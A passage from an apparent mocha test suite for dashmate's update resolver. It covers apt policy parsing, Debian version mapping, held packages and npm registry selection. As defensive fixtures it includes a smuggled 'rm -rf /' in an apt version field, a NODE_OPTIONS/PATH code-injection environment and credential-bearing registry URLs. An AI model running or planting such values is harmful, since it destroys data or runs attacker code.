import sinon from 'sinon';

import { debVersionFromSemver } from '../../../scripts/deb-version.mjs';
import resolveUpdateCandidate, {
  CANDIDATE_REASON,
  CANDIDATE_SOURCE,
  CANDIDATE_STATE,
  FETCH_STATUS,
  commandOptions,
  debVersionToApplicationVersion,
  defaultFetchJson,
  defaultRunCommand,
} from '../../../src/update/resolveUpdateCandidate.js';
import { INSTALL_METHODS } from '../../../src/update/detectInstallMethod.js';

const CURRENT_VERSION = '4.1.0';
const APT_GET_PATH = '/usr/bin/apt-get';
const APT_CACHE_PATH = '/usr/bin/apt-cache';
const DPKG_PATH = '/usr/bin/dpkg';
const DPKG_QUERY_PATH = '/usr/bin/dpkg-query';
const NPM_PREFIX = '/usr/local';
const NPM_PATH = `${NPM_PREFIX}/bin/npm`;
const NODE_EXEC_PATH = '/opt/node/bin/node';
const NODE_NPM_PATH = '/opt/node/bin/npm';
const REGISTRY_URL = 'https://registry.npmjs.org';

/**
 * @param {string} method
 * @param {Object} [evidence]
 * @return {Object}
 */
function detection(method, evidence = {}) {
  return {
    method,
    binPath: null,
    updateInstructions: 'update instructions',
    evidence: {
      hasUpdateInstructionsEnv: false,
      hasBinPathEnv: false,
      debPackageConfirmed: null,
      reason: 'detected',
      ...evidence,
    },
  };
}

/**
 * @param {string} candidate
 * @param {string} [installed]
 * @return {string}
 */
function policyOutput(candidate, installed = '4.1.0-1') {
  return [
    'dashmate:',
    `  Installed: ${installed}`,
    `  Candidate: ${candidate}`,
    '  Version table:',
    ...(candidate === '(none)' ? [] : [
      ` ${candidate === installed ? '***' : '   '} ${candidate} 500`,
      '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
    ]),
    ...(installed === '(none)' ? [] : [
      ...(candidate === installed ? [] : [` *** ${installed} 100`]),
      '        100 /var/lib/dpkg/status',
    ]),
    '',
  ].join('\n');
}

/**
 * @param {string|number} code
 * @return {Error}
 */
function execError(code) {
  const error = new Error(`command failed with ${code}`);

  error.code = code;

  return error;
}

/**
 * Build a real Response so the fetch defaults exercise the same body handling as production
 *
 * @param {Object|string} body
 * @param {Object} [init]
 * @return {Response}
 */
function jsonResponse(body, init = {}) {
  const payload = typeof body === 'string' ? body : JSON.stringify(body);

  return new Response(payload, {
    status: 200,
    ...init,
    headers: { 'content-type': 'application/json', ...init.headers },
  });
}

/**
 * Build a response whose body is produced on demand, so a test can observe how much of it was
 * read and whether it was released
 *
 * @param {Object} [options]
 * @param {number} [options.chunkSize]
 * @param {number} [options.chunkCount]
 * @param {Object} [options.init]
 * @return {{response: Response, counters: {pulls: number, cancelled: boolean}}}
 */
function streamingResponse({ chunkSize = 64 * 1024, chunkCount = 64, init = {} } = {}) {
  const counters = { pulls: 0, cancelled: false };

  const body = new ReadableStream({
    pull(controller) {
      counters.pulls += 1;

      if (counters.pulls > chunkCount) {
        controller.close();

        return;
      }

      controller.enqueue(new Uint8Array(chunkSize).fill(0x41));
    },
    cancel() {
      counters.cancelled = true;
    },
  });

  return {
    counters,
    response: new Response(body, {
      status: 200,
      ...init,
      headers: { 'content-type': 'application/json', ...init.headers },
    }),
  };
}

describe('resolveUpdateCandidate', () => {
  let runCommand;
  let pathExists;
  let fetchJson;

  /**
   * @param {string} candidate
   * @param {string} [installed]
   */
  function aptOffers(candidate, installed = '4.1.0-1') {
    runCommand.withArgs(APT_CACHE_PATH).resolves(policyOutput(candidate, installed));
  }

  /**
   * @param {Object} [overrides]
   * @return {Promise<Object>}
   */
  function resolveDeb(overrides = {}) {
    return resolveUpdateCandidate({
      installMethod: detection(INSTALL_METHODS.DEB),
      currentVersion: CURRENT_VERSION,
      platform: 'linux',
      env: {},
      runCommand,
      fetchJson,
      ...overrides,
    });
  }

  /**
   * @param {Object} [overrides]
   * @return {Promise<Object>}
   */
  function resolveNpm(overrides = {}) {
    return resolveUpdateCandidate({
      installMethod: detection(INSTALL_METHODS.NPM, { npmGlobalPrefix: NPM_PREFIX }),
      currentVersion: CURRENT_VERSION,
      platform: 'linux',
      env: {},
      nodeExecPath: NODE_EXEC_PATH,
      runCommand,
      pathExists,
      fetchJson,
      registryUrl: REGISTRY_URL,
      ...overrides,
    });
  }

  beforeEach(function beforeEach() {
    runCommand = this.sinon.stub().rejects(new Error('command not stubbed'));
    runCommand.withArgs(APT_CACHE_PATH).resolves(policyOutput('4.2.0-1'));
    // dpkg reports the package as wanted-installed and not held
    runCommand.withArgs(DPKG_QUERY_PATH).resolves('ii ');
    runCommand.withArgs(DPKG_PATH).resolves('');
    runCommand.withArgs(NPM_PATH).resolves(`${REGISTRY_URL}/\n`);

    pathExists = this.sinon.stub().resolves(false);
    pathExists.withArgs(NPM_PATH).resolves(true);

    fetchJson = this.sinon.stub().resolves({
      status: FETCH_STATUS.OK,
      body: { name: 'dashmate', version: '4.2.0' },
    });
  });

  describe('deb', () => {
    it('should report an update when apt offers a newer version', async () => {
      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.NEWER_VERSION_AVAILABLE);
      expect(candidate.source).to.equal(CANDIDATE_SOURCE.APT);
      expect(candidate.candidateVersion).to.equal('4.2.0');
      expect(candidate.installableVersion).to.equal('4.2.0');
      expect(candidate.packageVersion).to.equal('4.2.0-1');
      expect(candidate.currentVersion).to.equal(CURRENT_VERSION);
      expect(candidate.prerelease).to.be.false();
      expect(candidate.details.installedPackageVersion).to.equal('4.1.0-1');
    });

    it('should use the hosts apt policy without overriding its configured sources', async () => {
      await resolveDeb();

      const [file, args] = runCommand.withArgs(APT_CACHE_PATH).firstCall.args;

      expect(file).to.equal(APT_CACHE_PATH);
      expect(args).to.deep.equal(['policy', 'dashmate']);
    });

    it('should reject a candidate when only another version is from the Dash repository', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves([
        'dashmate:',
        '  Installed: 5.1.0-1',
        '  Candidate: 5.2.0-1',
        '  Version table:',
        '     5.2.0-1 500',
        '        500 https://mirror.example.org/dashmate stable/main amd64 Packages',
        ' *** 5.1.0-1 500',
        '        500 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
        '        100 /var/lib/dpkg/status',
      ].join('\n'));

      const candidate = await resolveDeb({ currentVersion: '5.1.0' });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.message).to.equal("Dash's apt repository is not enabled on this host");
    });

    it('should accept a Dash source with a four-digit apt pin priority', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves(policyOutput('4.2.0-1')
        .replace('        500 https://', '       1001 https://'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
    });

    it('should reject a Debian candidate shared by Dash and a second repository', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves(policyOutput('4.2.0-1')
        .replace(' ***', '        500 https://mirror.example.com/apt stable/main amd64 Packages\n ***'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.installableVersion).to.be.null();
    });

    it('should offer the first Debian beta to an operator running a dev build', async () => {
      aptOffers('5.1.0~beta.1-1', '5.1.0~~dev.11-1');

      const candidate = await resolveDeb({ currentVersion: '5.1.0-dev.11' });

      expect(candidate.installableVersion).to.equal('5.1.0-beta.1');
      expect(candidate.packageVersion).to.equal('5.1.0~beta.1-1');
      expect(runCommand.withArgs(DPKG_PATH).firstCall.args[1])
        .to.deep.equal(['--compare-versions', '5.1.0~beta.1-1', 'gt', '5.1.0~~dev.11-1']);
    });

    it('should report up to date when apt offers the running version', async () => {
      aptOffers('4.1.0-1');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.ALREADY_CURRENT);
      expect(candidate.candidateVersion).to.equal('4.1.0');
      expect(candidate.installableVersion).to.be.null();
    });

    it('should refuse a downgrade when apt offers an older version', async () => {
      aptOffers('4.0.0-1');
      runCommand.withArgs(DPKG_PATH).rejects(execError(1));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.CANDIDATE_OLDER);
      expect(candidate.candidateVersion).to.equal('4.0.0');
      expect(candidate.installableVersion).to.be.null();
    });

    it('should report a prerelease of a newer version under its own reason', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves([
        'dashmate:',
        '  Installed: 4.1.0-1',
        '  Candidate: 4.2.0~rc.1-1',
        '  Version table:',
        '     4.2.0~rc.1-1 600',
        '        600 https://apt.services.dash.org/dashmate testing/main amd64 Packages',
        ' *** 4.1.0-1 600',
        '        600 https://apt.services.dash.org/dashmate stable/main amd64 Packages',
        '        600 https://apt.services.dash.org/dashmate testing/main amd64 Packages',
        '        100 /var/lib/dpkg/status',
      ].join('\n'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.PRERELEASE_AVAILABLE);
      expect(candidate.candidateVersion).to.equal('4.2.0-rc.1');
      expect(candidate.installableVersion).to.equal('4.2.0-rc.1');
      expect(candidate.packageVersion).to.equal('4.2.0~rc.1-1');
      expect(candidate.prerelease).to.be.true();
    });

    it('should report a prerelease of the running version as a downgrade', async () => {
      // The tilde sorts below the release for apt too, so both orderings agree here; what must
      // not happen is the tilde being dropped and 4.1.0~rc.4 reading as 4.1.0
      aptOffers('4.1.0~rc.4-1');
      runCommand.withArgs(DPKG_PATH).rejects(execError(1));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.CANDIDATE_OLDER);
      expect(candidate.candidateVersion).to.equal('4.1.0-rc.4');
    });

    it('should read cached policy without refreshing the package lists', async () => {
      const candidate = await resolveDeb();

      expect(runCommand.withArgs(APT_GET_PATH)).to.have.not.been.called();
      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
    });

    it('should report unknown when apt is not installed', async () => {
      runCommand.withArgs(APT_CACHE_PATH).rejects(execError('ENOENT'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_MISSING);
      expect(candidate.candidateVersion).to.be.null();
    });

    it('should report unknown when apt fails', async () => {
      runCommand.withArgs(APT_CACHE_PATH).rejects(new Error('E: Could not open lock file'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_FAILED);
      expect(candidate.candidateVersion).to.be.null();
    });

    it('should report unknown when the installed package is the only available version', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves([
        'dashmate:',
        '  Installed: 4.1.0-1',
        '  Candidate: 4.1.0-1',
        '  Version table:',
        ' *** 4.1.0-1 100',
        '        100 /var/lib/dpkg/status',
      ].join('\n'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_SOURCES_MISSING);
    });

    it('should report unknown when apt has no candidate version', async () => {
      aptOffers('(none)', '(none)');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_NO_CANDIDATE);
      expect(candidate.candidateVersion).to.be.null();
    });

    it('should report unknown when apt-cache output carries no candidate line', async () => {
      runCommand.withArgs(APT_CACHE_PATH)
        .resolves('dashmate:\n  Installed: 4.1.0-1\n  Version table:\n');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_OUTPUT_MALFORMED);
    });

    it('should read the first candidate line rather than a later one', async () => {
      // apt is asked about one package, so a second stanza is not something to merge into the
      // answer: whatever it belongs to, the package asked about is reported first
      runCommand.withArgs(APT_CACHE_PATH).resolves([
        policyOutput('4.2.0-1'),
        'dashmate-nightly:',
        '  Installed: (none)',
        '  Candidate: 9.9.9-1',
        '',
      ].join('\n'));

      const candidate = await resolveDeb();

      expect(candidate.candidateVersion).to.equal('4.2.0');
    });

    it('should report unknown when apt-cache prints nothing', async () => {
      runCommand.withArgs(APT_CACHE_PATH).resolves('');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_NO_CANDIDATE);
    });

    it('should report unknown when apt-cache reports something that is not a package version', async () => {
      aptOffers('4.2.0-1 ; rm -rf /');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.APT_OUTPUT_MALFORMED);
      expect(candidate.candidateVersion).to.be.null();
      expect(candidate.packageVersion).to.be.null();
    });

    it('should report an installed field that is not a package version rather than dropping it', async () => {
      aptOffers('4.2.0-1', 'not a version');

      const candidate = await resolveDeb();

      expect(candidate.details.installedPackageVersion).to.be.null();
      expect(candidate.details.installedPackageVersionReported).to.equal('not a version');
    });

    it('should report unknown rather than a truncated version for the legacy deb scheme', async () => {
      // The version oclif used to emit carries a git sha where a prerelease tag belongs, and
      // shortening it to 4.1.0 would equate a release with an arbitrary build of it
      aptOffers('4.1.0.bfc80249b9-1');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.DEB_VERSION_UNMAPPABLE);
      expect(candidate.candidateVersion).to.be.null();
      expect(candidate.packageVersion).to.equal('4.1.0.bfc80249b9-1');
    });

    it('should not resolve a deb candidate on a platform that has no apt', async () => {
      const candidate = await resolveDeb({ platform: 'darwin' });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.UNSUPPORTED_PLATFORM);
      expect(runCommand).to.have.not.been.called();
    });
  });

  describe('deb rebuilds of the running version', () => {
    it('should report a rebuild of the installed package as an update', async () => {
      // A rebuild carries the same application version, so the semver comparison finds nothing
      // while apt has a package to install - which is how a fix to anything bundled in the deb,
      // the Node runtime above all, reaches a node
      aptOffers('4.1.0-2', '4.1.0-1');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.PACKAGE_REBUILD_AVAILABLE);
      expect(candidate.candidateVersion).to.equal('4.1.0');
      expect(candidate.installableVersion).to.equal('4.1.0');
      expect(candidate.packageVersion).to.equal('4.1.0-2');
      expect(candidate.details.installedPackageVersion).to.equal('4.1.0-1');
    });

    it('should ask dpkg, not semver, which package version is newer', async () => {
      aptOffers('4.1.0-2', '4.1.0-1');

      await resolveDeb();

      const [file, args] = runCommand.withArgs(DPKG_PATH).firstCall.args;

      expect(file).to.equal(DPKG_PATH);
      expect(args).to.deep.equal(['--compare-versions', '4.1.0-2', 'gt', '4.1.0-1']);
    });

    it('should stay up to date when dpkg says the offered package is not newer', async () => {
      // A pool that pruned the installed revision can offer an older one, and refusing that is
      // the same downgrade rule applied at the package level
      aptOffers('4.1.0-1', '4.1.0-2');
      runCommand.withArgs(DPKG_PATH).rejects(execError(1));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.ALREADY_CURRENT);
      expect(candidate.installableVersion).to.be.null();
    });

    it('should report unknown when dpkg cannot say which package version is newer', async () => {
      aptOffers('4.1.0-2', '4.1.0-1');
      runCommand.withArgs(DPKG_PATH).rejects(execError('ENOENT'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.PACKAGE_REBUILD_UNDETERMINED);
      expect(candidate.installableVersion).to.be.null();
    });

    it('should not look for a rebuild when the package versions are identical', async () => {
      aptOffers('4.1.0-1', '4.1.0-1');

      const candidate = await resolveDeb();

      expect(candidate.reason).to.equal(CANDIDATE_REASON.ALREADY_CURRENT);
      expect(runCommand.withArgs(DPKG_PATH)).to.have.not.been.called();
    });

    it('should report unknown when dpkg cannot order distinct application releases', async () => {
      runCommand.withArgs(DPKG_PATH).rejects(execError(2));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.installableVersion).to.be.null();
    });
  });

  describe('held packages', () => {
    it('should refuse to call an update installable while the package is held', async () => {
      runCommand.withArgs(DPKG_QUERY_PATH).resolves('hi ');

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.PACKAGE_HELD);
      expect(candidate.candidateVersion).to.equal('4.2.0');
      expect(candidate.installableVersion).to.be.null();
      expect(candidate.details.held).to.be.true();
    });

    it('should ask dpkg whether the package is held', async () => {
      await resolveDeb();

      const [file, args] = runCommand.withArgs(DPKG_QUERY_PATH).firstCall.args;

      expect(file).to.equal(DPKG_QUERY_PATH);
      // eslint-disable-next-line no-template-curly-in-string
      expect(args).to.deep.equal(['-W', '-f=${db:Status-Abbrev}', 'dashmate']);
    });

    it('should not spend a child process on the hold when there is nothing to install', async () => {
      aptOffers('4.1.0-1');

      await resolveDeb();

      expect(runCommand.withArgs(DPKG_QUERY_PATH)).to.have.not.been.called();
    });

    it('should report the update when the hold cannot be determined', async () => {
      runCommand.withArgs(DPKG_QUERY_PATH).rejects(execError('ENOENT'));

      const candidate = await resolveDeb();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.details.held).to.be.null();
    });
  });

  describe('debian version mapping', () => {
    it('should map a Debian package version onto the application version it packages', () => {
      expect(debVersionToApplicationVersion('4.1.0-1')).to.equal('4.1.0');
      expect(debVersionToApplicationVersion('4.1.0-2')).to.equal('4.1.0');
      expect(debVersionToApplicationVersion('4.1.0~rc.3-1')).to.equal('4.1.0-rc.3');
      expect(debVersionToApplicationVersion('1:4.2.0~beta.1-1')).to.equal('4.2.0-beta.1');
      expect(debVersionToApplicationVersion('4.1.0')).to.equal('4.1.0');
    });

    it('should decode stable, rc, dev, and rebuilt packages from the release version table', () => {
      [
        ['4.1.0', {}, '4.1.0-1'],
        ['4.1.0-rc.3', {}, '4.1.0~rc.3-1'],
        ['5.1.0-dev.11', {}, '5.1.0~~dev.11-1'],
        ['4.1.0', { revision: '2' }, '4.1.0-2'],
      ].forEach(([applicationVersion, options, debVersion]) => {
        expect(debVersionFromSemver(applicationVersion, options)).to.equal(debVersion);
        expect(debVersionToApplicationVersion(debVersion)).to.equal(applicationVersion);
      });
    });

    it('should keep a hyphenated prerelease tag whole and drop only the Debian revision', () => {
      expect(debVersionToApplicationVersion('4.1.0~rc.1-7')).to.equal('4.1.0-rc.1');
      expect(debVersionToApplicationVersion('4.1.0-rc.1-7')).to.equal('4.1.0-rc.1');
    });

    it('should refuse a package version whose epoch is not an epoch', () => {
      // Everything before the colon is dropped, so accepting anything there would let the part
      // that decides the version be chosen by whatever came before it
      expect(debVersionToApplicationVersion('1a:4.1.0-1')).to.be.null();
      expect(debVersionToApplicationVersion('4.1:0-1')).to.be.null();
    });

    it('should refuse tildes outside the prerelease separator', () => {
      expect(debVersionToApplicationVersion('4.1.0~~~dev.11-1')).to.be.null();
      expect(debVersionToApplicationVersion('4.1.0~rc~3-1')).to.be.null();
      expect(debVersionToApplicationVersion('4.1.0~rc.1~exp-1')).to.be.null();
    });

    it('should refuse a package version that carries no application version', () => {
      expect(debVersionToApplicationVersion('4.1.0.bfc80249b9-1')).to.be.null();
      expect(debVersionToApplicationVersion('4.1~0~rc.3-1')).to.be.null();
      expect(debVersionToApplicationVersion('git+https://example.com/x.git-1')).to.be.null();
      expect(debVersionToApplicationVersion('a:4.1.0-1')).to.be.null();
      expect(debVersionToApplicationVersion('')).to.be.null();
      expect(debVersionToApplicationVersion(null)).to.be.null();
    });
  });

  describe('npm', () => {
    it('should report an update when the registry offers a newer version', async () => {
      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.NEWER_VERSION_AVAILABLE);
      expect(candidate.source).to.equal(CANDIDATE_SOURCE.NPM_REGISTRY);
      expect(candidate.candidateVersion).to.equal('4.2.0');
      expect(candidate.installableVersion).to.equal('4.2.0');
      expect(fetchJson).to.have.been.calledOnceWith(`${REGISTRY_URL}/dashmate/latest`);
    });

    it('should report up to date when the registry offers the running version', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.OK, body: { name: 'dashmate', version: '4.1.0' } });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.ALREADY_CURRENT);
      expect(candidate.installableVersion).to.be.null();
    });

    it('should refuse a downgrade and never hand the older version back as installable', async () => {
      // A dist tag can be moved back to an older release, and apt's refusal to downgrade
      // does not cover this channel. The version is reported for display, but the field a
      // caller installs from stays empty.
      fetchJson.resolves({ status: FETCH_STATUS.OK, body: { name: 'dashmate', version: '4.0.5' } });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UP_TO_DATE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.CANDIDATE_OLDER);
      expect(candidate.candidateVersion).to.equal('4.0.5');
      expect(candidate.installableVersion).to.be.null();
    });

    it('should report a prerelease of a newer version under its own reason', async () => {
      fetchJson.resolves({
        status: FETCH_STATUS.OK,
        body: { name: 'dashmate', version: '4.2.0-rc.1' },
      });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.PRERELEASE_AVAILABLE);
      expect(candidate.candidateVersion).to.equal('4.2.0-rc.1');
      expect(candidate.prerelease).to.be.true();
    });

    it('should report unknown when the registry cannot be reached', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.NETWORK_ERROR, message: 'getaddrinfo ENOTFOUND' });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_UNREACHABLE);
      expect(candidate.candidateVersion).to.be.null();
    });

    it('should report unknown when the registry answers with an error status', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.HTTP_ERROR, statusCode: 403 });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_ERROR);
    });

    it('should report a rate limit as its own reason', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.HTTP_ERROR, statusCode: 429 });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_RATE_LIMITED);
    });

    it('should report a registry that does not carry the package yet as its own reason', async () => {
      // npm publishes about an hour after a release is tagged, so this is the normal answer in
      // the window between the two and must not read like a fault
      fetchJson.resolves({ status: FETCH_STATUS.HTTP_ERROR, statusCode: 404 });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_PACKAGE_MISSING);
    });

    it('should report an oversized response as its own reason', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.TOO_LARGE });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_RESPONSE_TOO_LARGE);
    });

    it('should report unknown when the registry answers with an unusable document', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.MALFORMED, message: 'Unexpected token <' });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_RESPONSE_MALFORMED);
    });

    it('should report unknown when the registry answers about another package', async () => {
      fetchJson.resolves({
        status: FETCH_STATUS.OK,
        body: { name: 'not-dashmate', version: '9.9.9' },
      });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_RESPONSE_MALFORMED);
      expect(candidate.candidateVersion).to.be.null();
    });

    it('should report unknown when the registry response carries no version', async () => {
      fetchJson.resolves({ status: FETCH_STATUS.OK, body: { name: 'dashmate' } });

      const candidate = await resolveNpm();

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.INVALID_VERSION);
    });
  });

  describe('npm registry selection', () => {
    it('should decline automatic replacement when detection has no npm global prefix', async () => {
      const candidate = await resolveNpm({ installMethod: detection(INSTALL_METHODS.NPM) });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.updateInstructions).to.include('the package manager that installed it');
      expect(fetchJson).to.have.not.been.called();
    });

    it('should keep a fixed diagnostic for a rejected registry from any configuration source', async () => {
      const explicit = await resolveNpm({ registryUrl: 'https://user:example@mirror.example.com' });
      const configured = await resolveNpm({
        registryUrl: null,
        env: { npm_config_registry: 'invalid URL text' },
      });

      expect(explicit.details.registryUrlIgnored).to.equal('invalid-registry-url');
      expect(configured.details.registryUrlIgnored).to.equal('invalid-registry-url');
      expect(explicit.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(configured.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(fetchJson).to.have.not.been.called();
    });
    it('should ask the registry npm itself would install from', async () => {
      const candidate = await resolveNpm({
        registryUrl: null,
        env: { npm_config_registry: 'https://npm.internal.example.com/' },
      });

      expect(fetchJson).to.have.been.calledOnceWith('https://npm.internal.example.com/dashmate/latest');
      expect(candidate.details.registryUrlSource).to.equal('environment');
    });

    it('should accept the uppercase spelling of the registry variable', async () => {
      await resolveNpm({
        registryUrl: null,
        env: { NPM_CONFIG_REGISTRY: 'https://npm.internal.example.com' },
      });

      expect(fetchJson).to.have.been.calledOnceWith('https://npm.internal.example.com/dashmate/latest');
    });

    it('should read the effective registry from npm config when caller and environment do not set one', async () => {
      runCommand.withArgs(NPM_PATH).resolves('https://mirror.internal.example.com/npm\n');

      const candidate = await resolveNpm({
        registryUrl: null,
        env: {
          HOME: '/home/dash',
          NODE_OPTIONS: '--require /tmp/evil.js',
          PATH: '/tmp/evil:/usr/bin',
        },
      });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.details.registryUrlSource).to.equal('npm-config');
      expect(candidate.details.registryUrl).to.equal('https://mirror.internal.example.com/npm/');
      expect(fetchJson).to.have.been.calledOnceWith('https://mirror.internal.example.com/npm/dashmate/latest');

      const [file, args, options] = runCommand.withArgs(NPM_PATH).firstCall.args;

      expect(file).to.equal(NPM_PATH);
      expect(args).to.deep.equal(['config', 'get', 'registry', '--global', '--prefix', NPM_PREFIX]);
      expect(options.env).to.deep.equal({
        PATH: '/opt/node/bin:/usr/sbin:/usr/bin:/sbin:/bin',
        LANG: 'C',
        LC_ALL: 'C',
        HOME: '/home/dash',
      });
    });

    it('should fall back to npm beside node when the global prefix has no npm binary', async () => {
      pathExists.withArgs(NPM_PATH).resolves(false);
      pathExists.withArgs(NODE_NPM_PATH).resolves(true);
      runCommand.withArgs(NODE_NPM_PATH).resolves('https://mirror.internal.example.com/\n');

      const candidate = await resolveNpm({ registryUrl: null, env: {} });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UPDATE_AVAILABLE);
      expect(candidate.details.registryUrl).to.equal('https://mirror.internal.example.com/');
      expect(runCommand.withArgs(NODE_NPM_PATH)).to.have.been.calledOnce();
    });

    it('should decline automatic replacement when npm cannot be located to read its registry', async () => {
      pathExists.withArgs(NPM_PATH).resolves(false);

      const candidate = await resolveNpm({ registryUrl: null, env: {} });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_CONFIG_UNREADABLE);
      expect(candidate.installableVersion).to.be.null();
      expect(candidate.details.registryUrl).to.be.null();
      expect(candidate.details.registryUrlSource).to.equal('npm-config');
      expect(fetchJson).to.have.not.been.called();
    });

    it('should decline automatic replacement when npm config get registry fails', async () => {
      runCommand.withArgs(NPM_PATH).rejects(new Error('npm failed with https://user:secret@mirror.example.com'));

      const candidate = await resolveNpm({ registryUrl: null, env: {} });

      expect(candidate.state).to.equal(CANDIDATE_STATE.UNKNOWN);
      expect(candidate.reason).to.equal(CANDIDATE_REASON.REGISTRY_CONFIG_UNREADABLE);
      expect(candidate.installableVersion).to.be.null();
      expect(candidate.message).to.not.include('secret');
      expect(fetchJson).to.have.not.been.called();
    });

    [
      'http://mirror.internal.example.com/',
      'https://user:secret@mirror.internal.example.com/',
      'https://mirror.internal.example.com/?token=secret',
      'https://mirror.internal.example.com/#frag',
      'https://mirror.internal.example.com/\nextra',
      '',
    ].forEach((npmOutput) => {
